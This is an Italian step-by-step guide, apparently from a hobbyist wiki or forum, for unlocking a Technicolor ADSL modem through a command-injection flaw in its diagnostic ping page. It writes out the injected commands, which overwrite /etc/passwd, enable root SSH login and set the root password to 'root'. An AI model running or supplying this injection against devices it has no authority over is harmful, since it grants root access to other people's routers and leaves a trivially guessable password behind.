Per sbloccare il modem,sfrutteremo un exploit nella pagina diagnostica-ping (http://192.168.1.1/modals/diagnostics-ping-modal.lp#) che ci farà eseguire comandi a piacere... come root! :)

Questo exploit è stato fixato nella versione 1.0.4 (TODO: di preciso quale?)

Attenzione, questa procedura è da esperti. Se non si è esperto, usare il tool per Windows.  
Si può usare il tool di Adeltax a https://repository.ilpuntotecnicoeadsl.com/files/Ansuel/AGTEF/AGTEF%20Unlocker.exe

Oppure eseguire lo sblocco manualmente, scrivendo i seguenti comandi, uno alla volta, preceduti da :::::::; nel campo "Indirizzo IP" e lanciando il comando "Invia una richiesta Ping" (nb: le linee precedute da # sono commenti)  
#Questo comando attiva l'accesso al sistema come root  
`sed -i '1croot:x:0:0:root:/root:/bin/ash' /etc/passwd  `  
#Questo comando attiva la possibilità di loggarsi con ssh come utente root usando una password  
`uci set dropbear.@dropbear[0].RootPasswordAuth='on'  `  
#Questo comando attiva la possibilità di loggarsi con ssh usando una password  
`uci set dropbear.@dropbear[0].PasswordAuth='on'  `  
#Questo comando attiva il server ssh  
`uci set dropbear.@dropbear[0].enable='1'  `  
#Questo comando salva a configurazione in modo che sia persistente  
`uci commit  `  
#Questo comando imposta la password di root a "root"  
`echo -e root root | passwd  `  
#Questo comando riavvia il server ssh. In alternativa è possibile riavviare tutto il modem nei classici modi oppure con reboot.  
`/etc/init.d/dropbear restart  `  

Bene, ora puoi autenticarti come ssh come root. Buon divertimento!

Fonti: https://weaponizedautism.wordpress.com/2017/07/14/vulnerabilities-in-technicolor-adsl-residential-gateways/